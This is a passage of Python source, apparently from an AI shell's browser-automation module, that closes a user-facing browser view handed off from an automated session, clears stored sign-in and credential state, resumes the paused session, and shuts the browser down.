    async def job(owner: _Owner) -> list[str]:
        watched = sorted(owner.signed_in_here)
        handoff = owner.view_handoff_key
        handoff_session = owner.browse_pages.get(handoff) if handoff else None
        owner.view = None
        owner.view_handoff_key = ""
        owner.view_hosts = set()
        owner.password_hosts = set()
        owner.signed_in_here = set()
        owner.view_failures = []
        owner.view_secret_needles = []
        owner.view_console = ViewConsole()
        owner.pending_credential = {}
        owner.pending_signin = ""
        owner.pending_nav = -1
        if handoff:
            if owner.view_webauthn is not None:
                with contextlib.suppress(Exception):
                    await owner.view_webauthn.detach()
                owner.view_webauthn = None
            if handoff_session is not None:
                with contextlib.suppress(Exception):
                    handoff_session.page._aish_view_active = False
                handoff_session.paused_for_view = False
                handoff_session.pause_reason = ""
                handoff_session.paused_at = 0.0
                handoff_session.touched = time.monotonic()
                handoff_session.handoff_resumed_epoch = handoff_session.epoch
                handoff_session.epoch += 1
                if handoff_session.saved_viewport is not None:
                    with contextlib.suppress(Exception):
                        await handoff_session.page.set_viewport_size(
                            handoff_session.saved_viewport
                        )
                    handoff_session.saved_viewport = None
                return watched
            if owner.browse_pages:
                return watched
        await owner.close_now()  # next read relaunches off-screen at full size
        return watched

    return _submit(job, 60.0)


def _view_was_cold() -> bool:
    global _OWNER
    if _OWNER is None or not _OWNER.is_alive():
        return False
    return bool(getattr(_OWNER.owner, "view_cold", False))  # type: ignore[attr-defined]


def view_is_open() -> bool:
    global _OWNER
    if _OWNER is None or not _OWNER.is_alive():
        return False
    try:
        async def check(owner):
            return owner.view is not None

        return bool(_submit(check, timeout=15.0))
    except Exception:  # noqa: BLE001 — a wedged browser is not an open view
        return False


def shutdown() -> None:
    """Close the browser now (tests, and `/browser close`) — the owner's own
    on-screen Chrome included."""
    close_screen()
    if _OWNER is None or not _OWNER.is_alive():
        return
    try:
        async def close(owner):
            await owner.close_now()

        _submit(close, timeout=30.0)
    except Exception:  # noqa: BLE001 — shutdown is best effort
        pass
